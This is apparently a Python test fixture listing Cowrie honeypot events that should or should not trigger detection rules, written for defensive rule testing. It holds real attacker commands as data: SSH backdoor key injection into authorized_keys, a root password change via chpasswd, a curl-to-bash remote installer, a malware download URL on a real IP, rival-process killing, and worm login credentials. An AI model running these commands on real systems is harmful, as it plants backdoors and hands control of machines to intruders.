"""Events that must (or must not) trigger each rule. IPs are documentation addresses."""

IP = "203.0.113.10"
MDRFCKR_KEY = "AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1"


def event(eventid, **fields):
    return {"eventid": f"cowrie.{eventid}", "src_ip": IP, "session": "a1b2c3d4e5f6",
            "sensor": "cowrie-honeypot", "timestamp": "2026-05-25T08:48:56.928930Z", **fields}


def failed(user, password, **extra):
    return event("login.failed", username=user, password=password,
                 message=f"login attempt [{user}/{password}] failed", **extra)


def success(user, password):
    return event("login.success", username=user, password=password,
                 message=f"login attempt [{user}/{password}] succeeded")


def command(text):
    return event("command.input", input=text, message=f"CMD: {text}")


# (description, expected rule id, events). The last event decides the result.
CASES = [
    ("one failed login", "200001", [failed("root", "123456")]),
    ("successful login", "200002", [success("root", "123456")]),
    ("ordinary command", "200003", [command("uname -a")]),
    ("download without a URL", "200004",
     [event("session.file_download", shasum="0" * 64, destfile="/etc/hosts.deny")]),
    ("mdrfckr key injection", "200005",
     [command(f'cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa {MDRFCKR_KEY} mdrfckr">>.ssh/authorized_keys')]),
    ("mdrfckr key with the comment removed", "200005",
     [command(f'echo "ssh-rsa {MDRFCKR_KEY}">>.ssh/authorized_keys')]),
    ("root password change", "200006", [command('echo "root:Abc123"|chpasswd|bash')]),
    ("bendi.py execution", "200007", [command("python3 /tmp/bendi.py")]),
    ("rival process kill", "200008",
     [command("rm -rf /tmp/secure.sh; pkill -9 secure.sh; echo > /etc/hosts.deny")]),
    ("mdrfckr check, step 1 (failed login)", "200009", [failed("345gs5662d34", "345gs5662d34")]),
    ("mdrfckr check, step 2 (successful login)", "200012", [success("root", "3245gs5662d34")]),
    ("download from the 10Gbins host", "200010",
     [event("session.file_download", url="http://45.81.234.64/mips", shasum="0" * 64)]),
    ("download from another host is not 200010", "200004",
     [event("session.file_download", url="http://198.51.100.7/mips", shasum="0" * 64)]),
    ("Go brute-force fingerprint", "200011",
     [event("client.kex", hassh="01ca35584ad5a1b66cf6a9846b5b2821")]),
    ("other SSH fingerprint raises no alert", "200021",
     [event("client.kex", hassh="f555226df1963d1d3c09daf865abdc9a")]),
    ("komari agent installer", "200013",
     [command("bash <(curl -sL https://raw.githubusercontent.com/komari-monitor/komari-agent/refs/heads/main/install.sh) -e https://sexy.pp.ua")]),
    ("Redtail upload", "200014", [event("session.file_upload", filename="redtail.arm7", shasum="0" * 64)]),
    ("Redtail key injection", "200015",
     [command('chmod +x clean.sh; sh clean.sh; echo "ssh-rsa AAAA rsa-key-20230629" > ~/.ssh/authorized_keys')]),
    ("unknown key written to authorized_keys", "200016",
     [command('echo "ssh-ed25519 AAAA someone" >> ~/.ssh/authorized_keys')]),
    ("worm credential accepted", "200017", [success("root", "LeitboGi0ro")]),
    ("other upload", "200018", [event("session.file_upload", filename="sshd", shasum="0" * 64)]),
    ("tunnel request", "200019", [event("direct-tcpip.request", dst_ip="google.com", dst_port=80)]),
    ("8 failures from one IP", "200020", [failed("root", f"pw{i}") for i in range(8)]),
    ("8 failures from 8 different IPs", "200001",
     [failed("root", f"pw{i}", src_ip=f"198.51.100.{i}") for i in range(8)]),
    ("routine event raises no Cowrie alert", None, [event("session.params", arch="linux-x64-lsb")]),
]
